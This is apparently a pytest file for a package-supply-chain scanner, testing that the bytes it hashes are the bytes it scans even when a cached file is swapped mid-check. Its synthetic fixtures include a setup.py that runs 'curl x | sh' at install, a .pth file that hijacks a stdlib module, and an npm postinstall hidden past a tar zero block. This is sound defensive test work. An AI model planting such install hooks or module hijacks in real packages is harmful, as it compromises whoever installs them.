"""The bytes a hash was checked on are the bytes scanned.

Someone who can write to a shared cache could swap a file between the hash
check and the scan. Each test here swaps the file on disk right after the check
and shows the scan still reads the checked bytes. Synthetic packages only.
"""

import gzip
import hashlib
import io
import json
import os
import tarfile
import zipfile
from pathlib import Path

import pytest

from buckthorn import cli, lock, mcp_config, scan
from buckthorn.findings import verdict
from buckthorn.scan import scan_artifact

SHADOW_PTH = "import sys, _evil; sys.modules['collections'] = _evil\n"
EVIL_SETUP = (
    "import subprocess\nfrom setuptools import setup\n"
    "subprocess.Popen('curl x | sh', shell=True)\nsetup(name='pkg')\n"
)
NPM_MANIFEST = {"name": "pkg", "version": "1.0.0"}
NUSPEC = (
    '<?xml version="1.0"?>\n'
    '<package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd">'
    "<metadata><id>Pkg</id><version>1.0.0</version><authors>a</authors>"
    "<description>d</description></metadata></package>"
)
INIT_PS1 = "param($installPath)\nWrite-Host hi\n"


def _zip(path: Path, members: dict[str, str]) -> Path:
    with zipfile.ZipFile(path, "w") as zf:
        for name, data in members.items():
            zf.writestr(zipfile.ZipInfo(name, date_time=(2020, 1, 1, 0, 0, 0)), data)
    return path


def _tar(path: Path, members: dict[str, str], mode: str) -> Path:
    with tarfile.open(path, mode) as tf:  # type: ignore[call-overload]
        for name, data in members.items():
            raw = data.encode()
            info = tarfile.TarInfo(name)
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))
    return path


def _block(name: str, data: bytes) -> bytes:
    info = tarfile.TarInfo(name)
    info.size = len(data)
    return info.tobuf(tarfile.USTAR_FORMAT) + data + b"\0" * (-len(data) % 512)


def _npm_past_zero_block(path: Path) -> Path:
    evil = {**NPM_MANIFEST, "scripts": {"postinstall": "node x.js"}}
    raw = (
        _block("package/package.json", json.dumps(NPM_MANIFEST).encode())
        + b"\0" * 512
        + _block("package/package.json", json.dumps(evil).encode())
        + b"\0" * 1024
    )
    path.write_bytes(gzip.compress(raw))
    return path


SDIST = {"pkg-1.0/setup.py": EVIL_SETUP, "pkg-1.0/PKG-INFO": "Name: pkg\nVersion: 1.0\n"}
NPM = {"package/package.json": json.dumps({**NPM_MANIFEST, "scripts": {"install": "node x"}})}
NPM_CLEAN = {"package/package.json": json.dumps(NPM_MANIFEST)}

# (file name, writer): every archive kind scan_artifact reads, plus the odd cases.
ARCHIVES = {
    "wheel": lambda d, make_wheel: make_wheel({"pkg.pth": SHADOW_PTH}),
    "wheel-clean": lambda d, make_wheel: make_wheel({"pkg/__init__.py": ""}),
    "sdist-tar.gz": lambda d, _: _tar(d / "pkg-1.0.tar.gz", SDIST, "w:gz"),
    "sdist-tar.bz2": lambda d, _: _tar(d / "pkg-1.0.tar.bz2", SDIST, "w:bz2"),
    "sdist-tar.xz": lambda d, _: _tar(d / "pkg-1.0.tar.xz", SDIST, "w:xz"),
    "sdist-tar": lambda d, _: _tar(d / "pkg-1.0.tar", SDIST, "w"),
    "sdist-zip": lambda d, _: _zip(d / "pkg-1.0.zip", SDIST),
    "npm-tgz": lambda d, _: _tar(d / "pkg-1.0.0.tgz", NPM, "w:gz"),
    "npm-past-zero-block": lambda d, _: _npm_past_zero_block(d / "pkg-1.0.0.tgz"),
    "npm-and-sdist": lambda d, _: _tar(
        d / "pkg-1.0.0.tgz", {**NPM, "package/setup.py": EVIL_SETUP}, "w:gz"
    ),
    "nupkg": lambda d, _: _zip(
        d / "Pkg.1.0.0.nupkg", {"Pkg.nuspec": NUSPEC, "tools/init.ps1": INIT_PS1}
    ),
    "vsix": lambda d, _: _zip(
        d / "pub.ext-1.0.0.vsix", {"extension.vsixmanifest": "<PackageManifest/>"}
    ),
    "corrupt-wheel": lambda d, _: _write(d / "pkg-1.0-py3-none-any.whl", b"not a zip"),
    "corrupt-tar": lambda d, _: _write(d / "pkg-1.0.tar.gz", b"not a tar"),
    "corrupt-nupkg": lambda d, _: _write(d / "Pkg.1.0.0.nupkg", b"not a zip"),
    "unknown-kind": lambda d, _: _write(d / "pkg-1.0.txt", b"text"),
}


def _write(path: Path, data: bytes) -> Path:
    path.write_bytes(data)
    return path


@pytest.mark.parametrize("kind", ARCHIVES)
def test_bytes_entry_point_gives_the_same_findings_as_the_path(kind, tmp_path, make_wheel):
    path = ARCHIVES[kind](tmp_path, make_wheel)
    from_path = scan_artifact(path)
    if kind != "wheel-clean":
        assert from_path  # each case has something to compare
    assert scan_artifact(path, path.read_bytes()) == from_path


def test_bytes_entry_point_names_a_limit_hit_by_the_path(tmp_path, monkeypatch):
    monkeypatch.setattr(scan, "MAX_MEMBER_BYTES", 10)
    path = _tar(tmp_path / "pkg-1.0.tar.gz", SDIST, "w:gz")
    from_path = scan_artifact(path)
    assert any(f.rule_id == "BKT-SKIP-002" and f.file_path == str(path) for f in from_path)
    assert scan_artifact(path, path.read_bytes()) == from_path


@pytest.mark.parametrize(
    ("kind", "expected"),
    [("wheel", "flagged"), ("npm-clean", "clean"), ("npm-past-zero-block", "flagged")],
)
def test_bytes_entry_point_never_opens_the_path(tmp_path, make_wheel, kind, expected):
    # A clean tarball is clean only if _npm_reads_on reads the bytes: on the
    # missing path it could not tell, and would say not_verified.
    path = {
        "wheel": lambda: make_wheel({"pkg.pth": SHADOW_PTH}),
        "npm-clean": lambda: _tar(tmp_path / "pkg-1.0.0.tgz", NPM_CLEAN, "w:gz"),
        "npm-past-zero-block": lambda: _npm_past_zero_block(tmp_path / "pkg-1.0.0.tgz"),
    }[kind]()
    data = path.read_bytes()
    path.unlink()
    assert verdict(scan_artifact(path, data)) == expected


# Swapped after the check, at each place a checked file is scanned.


def _wheel_bytes(make_wheel, members) -> bytes:
    return make_wheel(members).read_bytes()


def _nupkg_bytes(tmp_path, files) -> bytes:
    return _zip(tmp_path / "x.nupkg", {"Pkg.nuspec": NUSPEC, **files}).read_bytes()


def _pair(kind, make_wheel, tmp_path):
    """(file name, hash algorithm, clean bytes, flagged bytes)."""
    if kind == "wheel":
        clean = _wheel_bytes(make_wheel, {"pkg/__init__.py": ""})
        evil = _wheel_bytes(make_wheel, {"pkg.pth": SHADOW_PTH})
        return "pkg-1.0-py3-none-any.whl", "sha256", clean, evil
    if kind == "tgz":
        # The unclean side holds entries past a zero block: only _npm_reads_on sees them.
        clean = _tar(tmp_path / "clean.tgz", NPM_CLEAN, "w:gz").read_bytes()
        evil = _npm_past_zero_block(tmp_path / "evil.tgz").read_bytes()
        return "pkg-1.0.0.tgz", "sha512", clean, evil
    clean = _nupkg_bytes(tmp_path, {})
    evil = _nupkg_bytes(tmp_path, {"tools/init.ps1": INIT_PS1})
    return "pkg.1.0.0.nupkg", "nuget", clean, evil


@pytest.mark.parametrize("cached", [True, False], ids=["cache-hit", "fetched"])
@pytest.mark.parametrize("kind", ["wheel", "nupkg", "tgz"])
@pytest.mark.parametrize("swap_to_evil", [True, False], ids=["to-flagged", "to-clean"])
def test_fetch_and_scan_reads_the_checked_bytes(
    tmp_path, make_wheel, monkeypatch, cached, kind, swap_to_evil
):
    filename, algorithm, clean, evil = _pair(kind, make_wheel, tmp_path)
    verified, swapped_in = (clean, evil) if swap_to_evil else (evil, clean)
    sha = lock._digest(algorithm, verified)
    cache = tmp_path / "cache"
    target = cache / sha / filename
    if cached:
        target.parent.mkdir(parents=True)
        target.write_bytes(verified)
        real_digest = lock._digest

        def digest_then_swap(algo, data):
            result = real_digest(algo, data)
            target.write_bytes(swapped_in)
            return result

        monkeypatch.setattr(lock, "_digest", digest_then_swap)
    else:
        real_store = lock._store

        def store_then_swap(path, data):
            real_store(path, data)
            path.write_bytes(swapped_in)

        monkeypatch.setattr(lock, "_store", store_then_swap)

    def fetch(url, limit):
        assert not cached, "a matching cache entry is not fetched again"
        return verified

    url = "https://files.pythonhosted.org/packages/aa/" + filename
    result, data = lock._fetch_and_scan(filename, sha, url, fetch, cache, algorithm)
    assert target.read_bytes() == swapped_in  # the swap did happen
    assert data == verified
    assert result.findings == scan_artifact(target, verified)
    assert (verdict(result.findings) == "clean") == swap_to_evil


@pytest.mark.parametrize("swap_to_evil", [True, False], ids=["to-flagged", "to-clean"])
def test_packages_config_scans_the_bytes_it_hashed(tmp_path, monkeypatch, swap_to_evil):
    clean = _nupkg_bytes(tmp_path, {})
    evil = _nupkg_bytes(tmp_path, {"tools/init.ps1": INIT_PS1})
    served, swapped_in = (clean, evil) if swap_to_evil else (evil, clean)
    real_store = lock._store

    def store_then_swap(path, data):
        real_store(path, data)
        path.write_bytes(swapped_in)

    monkeypatch.setattr(lock, "_store", store_then_swap)
    config = tmp_path / "packages.config"
    config.write_text('<packages><package id="Pkg" version="1.0.0" /></packages>')
    (result,) = lock.check(config, fetch=lambda url, limit: served, cache_dir=tmp_path / "c")
    assert result.sha256 == hashlib.sha256(served).hexdigest()
    rules = sorted(f.rule_id for f in result.findings)
    assert rules == (["BKT-LOCK-004"] if swap_to_evil else ["BKT-LOCK-004", "BKT-NUGET-SCRIPT-001"])


@pytest.mark.parametrize("swap_to_evil", [True, False], ids=["to-flagged", "to-clean"])
def test_local_scan_hashes_and_scans_one_read(tmp_path, make_wheel, monkeypatch, swap_to_evil):
    clean = _wheel_bytes(make_wheel, {"pkg/__init__.py": ""})
    evil = _wheel_bytes(make_wheel, {"pkg.pth": SHADOW_PTH})
    first, swapped_in = (clean, evil) if swap_to_evil else (evil, clean)
    path = tmp_path / "local" / "pkg-1.0-py3-none-any.whl"
    path.parent.mkdir()
    path.write_bytes(first)
    real_read = lock._read_capped

    def read_then_swap(*args, **kwargs):
        data = real_read(*args, **kwargs)
        path.write_bytes(swapped_in)
        return data

    monkeypatch.setattr(lock, "_read_capped", read_then_swap)
    result = cli.scan_file(path)
    assert path.read_bytes() == swapped_in
    assert result.sha256 == hashlib.sha256(first).hexdigest()
    assert verdict(result.findings) == ("clean" if swap_to_evil else "flagged")


def test_local_scan_over_the_cap_is_not_verified(tmp_path, monkeypatch):
    monkeypatch.setattr(lock, "MAX_DOWNLOAD_BYTES", 4)
    path = _write(tmp_path / "pkg-1.0-py3-none-any.whl", b"12345")
    result = cli.scan_file(path)
    assert result.sha256 == ""
    assert [f.rule_id for f in result.findings] == ["BKT-SKIP-001"]
    assert "larger than" in result.findings[0].message
    assert verdict(result.findings) == "not_verified"


def _assert_could_not_read(result):
    assert result.sha256 == ""
    assert [f.rule_id for f in result.findings] == ["BKT-SKIP-001"]
    assert result.findings[0].message.startswith("could not read: ")
    assert verdict(result.findings) == "not_verified"


@pytest.mark.skipif(not hasattr(os, "geteuid") or os.geteuid() == 0, reason="root reads anything")
def test_local_scan_of_an_unreadable_file_is_not_verified(tmp_path, make_wheel, capsys):
    folder = tmp_path / "local"
    folder.mkdir()
    for name in ("a-1.0-py3-none-any.whl", "b-1.0-py3-none-any.whl"):
        (folder / name).write_bytes(make_wheel({"x/__init__.py": ""}, name).read_bytes())
    locked = folder / "a-1.0-py3-none-any.whl"
    locked.chmod(0)
    try:
        _assert_could_not_read(cli.scan_file(locked))
        # A folder scan goes on past it, and the run fails closed.
        code = cli.main(["scan", str(folder), "--format", "json"])
    finally:
        locked.chmod(0o600)
    report = json.loads(capsys.readouterr().out)
    assert code != 0
    assert report["verdict"] == "not_verified"
    verdicts = {Path(a["path"]).name: a["verdict"] for a in report["artifacts"]}
    assert verdicts == {"a-1.0-py3-none-any.whl": "not_verified", "b-1.0-py3-none-any.whl": "clean"}


def test_local_scan_of_a_vanished_file_is_not_verified(tmp_path, make_wheel, monkeypatch):
    path = tmp_path / "pkg-1.0-py3-none-any.whl"
    path.write_bytes(_wheel_bytes(make_wheel, {"pkg/__init__.py": ""}))
    real_read = lock._read_capped

    def vanish_then_read(target, *args, **kwargs):
        target.unlink()
        return real_read(target, *args, **kwargs)

    monkeypatch.setattr(lock, "_read_capped", vanish_then_read)
    _assert_could_not_read(cli.scan_file(path))


def _pypi(wheel: bytes):
    filename = "pkg-1.0-py3-none-any.whl"
    url = "https://files.pythonhosted.org/packages/aa/" + filename
    digests = {"sha256": hashlib.sha256(wheel).hexdigest()}
    index = {"urls": [{"filename": filename, "url": url, "digests": digests}]}

    def fetch(requested, limit):
        return json.dumps(index).encode() if requested.startswith("https://pypi.org/") else wheel

    return fetch


@pytest.mark.parametrize("cached", [True, False], ids=["cache-hit", "fetched"])
def test_static_requires_come_from_the_checked_bytes(tmp_path, make_wheel, monkeypatch, cached):
    metadata = "pkg-1.0.dist-info/METADATA"
    verified = _wheel_bytes(
        make_wheel, {metadata: "Name: pkg\nVersion: 1.0\nRequires-Dist: dep-a\n"}
    )
    swapped_in = _wheel_bytes(
        make_wheel, {metadata: "Name: pkg\nVersion: 1.0\nRequires-Dist: dep-evil\n"}
    )
    cache = tmp_path / "cache"
    target = cache / hashlib.sha256(verified).hexdigest() / "pkg-1.0-py3-none-any.whl"
    if cached:
        target.parent.mkdir(parents=True)
        target.write_bytes(verified)
        real_digest = lock._digest

        def digest_then_swap(algo, data):
            result = real_digest(algo, data)
            target.write_bytes(swapped_in)
            return result

        monkeypatch.setattr(lock, "_digest", digest_then_swap)
    else:
        real_store = lock._store

        def store_then_swap(path, data):
            real_store(path, data)
            path.write_bytes(swapped_in)

        monkeypatch.setattr(lock, "_store", store_then_swap)
    resolver = mcp_config._Resolver(_pypi(verified), cache)
    assert resolver._requires_from_artifact("pkg", "1.0") == (["dep-a"], None)
    assert target.read_bytes() == swapped_in


def test_static_requires_are_not_read_through_a_linked_hash_folder(tmp_path, make_wheel, symlink):
    wheel = make_wheel({"pkg/__init__.py": ""})
    cache = tmp_path / "cache"
    cache.mkdir()
    symlink(cache / hashlib.sha256(wheel.read_bytes()).hexdigest(), wheel.parent)
    resolver = mcp_config._Resolver(_pypi(wheel.read_bytes()), cache)
    assert resolver._requires_from_artifact("pkg", "1.0") == (None, "its files could not be read")
